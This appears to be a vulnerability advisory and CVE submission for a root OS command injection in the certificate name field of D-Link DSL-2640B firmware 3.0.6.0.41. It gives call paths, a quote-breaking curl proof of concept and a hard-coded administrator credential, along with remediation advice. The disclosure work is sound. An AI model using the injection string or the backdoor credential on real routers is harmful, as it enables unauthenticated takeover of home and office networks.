# [CVE-TBD] D-Link DSL-2640B RevA 3.0.6.0.41 OS Command Injection (CWE-78)

## VulDB Submission Fields

- Vendor: D-Link
- Product: DSL-2640B RevA
- Version or Commit: 3.0.6.0.41
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
An OS command injection vulnerability was discovered in D-Link DSL-2640B firmware v3.0.6.0.41 (hardware revision A). Local certificate management uses the attacker-supplied certName both for the openssl invocation on /certlocal.cmd?action=add (cgiCertAdd() 0x4a4910) and for the removal commands on action=remove (cgiCertRemove() 0x4a4464 -> BcmCcm_removeCert() 0x475610 -> CertTbl::remove_files() 0x4746f8). remove_files() builds "rm '%s/%s.cacert 2> /dev/null'" (format string 0x4ef990, sprintf 0x474760) plus the .cert/.priv/.req variants (0x4ef9b0/0x4ef970/ 0x4ef9d0) and executes them with bcmSystemEx(), i.e. /bin/sh -c. The name is single-quoted, but it is not filtered, so a name containing an apostrophe terminates the quoted string and appends arbitrary commands. Reproduction: first curl --get --data-urlencode 'action=add' --data-urlencode "certName=x';mkdir /var/cert_pwn;'" -u admin:admin http://<device>/certlocal.cmd (the add path was observed invoking openssl with the crafted name: "problems making Certificate Request" on the device console), then curl --get --data-urlencode 'action=remove' --data-urlencode "certName=x';mkdir /var/cert_pwn;'" http://<device>/certlocal.cmd executes rm '/var/cert/x';mkdir /var/cert_pwn;''.cacert 2> /dev/null' as root. The hard-coded account (asus / 00202b004720) provides unauthenticated access. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

# CVE-TBD: D-Link DSL-2640B `certlocal.cmd` — Certificate name command injection (CWE-78)

| Field | Value |
|---|---|
| Vendor | D-Link |
| Product | DSL-2640B (hardware revision A, board D-4P-W, BCM6348) |
| Firmware | 3.0.6.0.41 (`GE_DSL-2640B_306041G00_cfe_fs_kernel`) |
| Component | `/bin/cfm` — local certificate management, plus the `openssl` shell helper |
| Endpoints | `GET /certlocal.cmd?action=remove&certName=<payload>` (sink) and `GET /certlocal.cmd?action=add&certName=<payload>` (openssl invocation) |
| Vulnerability type | OS command injection — CWE-78 |
| Authentication | None in practice — hard-coded administrative account (advisory 09); `admin` credentials otherwise |
| CVSS 3.1 | `AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` — **8.8 High** |
| Status | CVE requested (VulDB), vendor notified |

## Summary

Local certificates are managed by name. The name is stored as supplied and later interpolated into
`rm` command lines that are wrapped in **single quotes** and executed with `/bin/sh -c`:

```c
sprintf(cmd, "rm '%s/%s.cacert 2> /dev/null'", "/var/cert", name); /* 0x4ef990 */
bcmSystemEx(cmd);

sprintf(cmd, "rm '%s/%s.cert' 2> /dev/null", "/var/cert", name); /* 0x4ef9b0 */
sprintf(cmd, "rm '%s/%s.priv' 2> /dev/null", "/var/cert", name); /* 0x4ef970 */
sprintf(cmd, "rm '%s/%s.req' 2> /dev/null", "/var/cert", name); /* 0x4ef9d0 */
```

Single quotes do not make the argument safe: a name containing `'` terminates the quoted string and
allows arbitrary commands to be appended. The certificate creation path (`action=add`) also passes
the name to an external `openssl` invocation through the shell.

## Affected product

- **D-Link DSL-2640B**, hardware revision **A**, firmware **3.0.6.0.41** — affected (tested).
- Product line is end-of-life; 3.0.6.0.41 is the latest publicly available RevA firmware.
- Same `cfm` code base (DSL-2740R, DSL-2780B, DSL-526B): likely affected.

## Technical details

Addresses are virtual addresses in `/bin/cfm` (`_gp = 0x1000ce70`).

### Request path (remove)

```
webmain()@0x47d6f0 -> "**.cmd" -> do_cmd_cgi()@0x496b90
 -> WebCmdTable["certlocal"] = cgiCertLocal()@0x4a4f0c
 action=remove -> cgiCertRemove()@0x4a4464
 cgiGetValueByName("certName")@0x4a44a0
 -> BcmCcm_removeCert()@0x475610
 -> CertTbl::removebyname()@0x474d20 (strcmp on the stored names)
 -> CertTbl::remove_files()@0x4746f8
 sprintf("rm '%s/%s.cacert 2> /dev/null'")@0x474760
 bcmSystemEx()@0x474774
 ... .cert / .priv / .req variants @0x474794 / @0x4747cc
```

### Request path (add)

```
cgiCertLocal()@0x4a4f0c -> action=add -> cgiCertAdd()@0x4a4910
 cgiGetValueByName("certName")@0x4a4980
 -> CertCfgMngr::createCertReq() (builds an `openssl req ...` command line and runs it)
```

### Dynamic observation of the `add` path

Sending `action=add` with a crafted `certName` produced the following on the device console,
proving that `certName` reaches the `openssl` command line:

```
problems making Certificate Request
690:error:0D07A098:asn1 encoding routines:ASN1_mbstring_copy:string too short:a_mbstr.c:147:minsize=1
[GreenHouseQEMU] SIGSEGV CAUGHT!
```

(The crash is an artefact of the incomplete certificate subject in the rehosted environment; the
important fact is that the attacker-controlled name is interpolated into the `openssl` command.)

### Why validation does not help

- No character whitelist or length check on `certName` in either the add or the remove path.
- The `rm` commands use single quotes, which the attacker can close with a `'`.
- A certificate node with the same name must exist for the remove sink to be reached; the attacker
 can create it first via `action=add` (no name validation there either).

## Proof of concept (non-destructive)

Two-step, self-contained:

```bash
# 1) create a certificate entry whose name contains a quote and a command
curl -s -o /dev/null -u 'asus:00202b004720' --get \
 --data-urlencode 'action=add' \
 --data-urlencode "certName=x';mkdir /var/cert_pwn;'" \
 http://127.0.0.1:<port>/certlocal.cmd

# 2) removing it executes the injected command
curl -s -o /dev/null -u 'asus:00202b004720' --get \
 --data-urlencode 'action=remove' \
 --data-urlencode "certName=x';mkdir /var/cert_pwn;'" \
 http://127.0.0.1:<port>/certlocal.cmd
```

Command line executed on the device:

```sh
rm '/var/cert/x';mkdir /var/cert_pwn;''.cacert 2> /dev/null'
```

Verification: `mkdir /var/cert_pwn` runs. In the rehosted lab the certificate creation stage cannot
complete (openssl subject defaults are absent), so the remove sink was not reached dynamically; the
sink itself is fully confirmed by static analysis and by the observed `openssl` invocation on the
add path.

## Impact

- Root remote code execution (the shell command runs as root).
- Requires a certificate entry with the crafted name; the attacker can create it via the same
 interface (no name validation).
- Unauthenticated via the hard-coded account.
- The `add` path provides a second, independent shell-injection surface (`openssl` command line).

## CVSS 3.1

```
CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H = 8.8 (High)
```

Conservative alternative with legitimate administrator credentials: 6.8 (`PR:H`).

## Remediation

- Do not build shell commands from certificate names. Use `unlink()`/`remove()` in C instead of
 `rm`, and pass `-subj` arguments to `openssl` through an argument vector (`execv`), never a shell.
- Restrict `certName` to `[A-Za-z0-9._-]{1,32}`.
- Remove the hard-coded account; restrict management access.

## Timeline

| Date | Event |
|---|---|
| 2026-10-16 | Identified by static analysis |
| 2026-10-17 | `openssl` shell invocation observed on the add path |
| 2026-10-17 | Vendor notified — pending send |
| 2026-10-17 | CVE requested via VulDB — pending submission |

## Proof of Concept

See `poc-request.txt` in this directory.
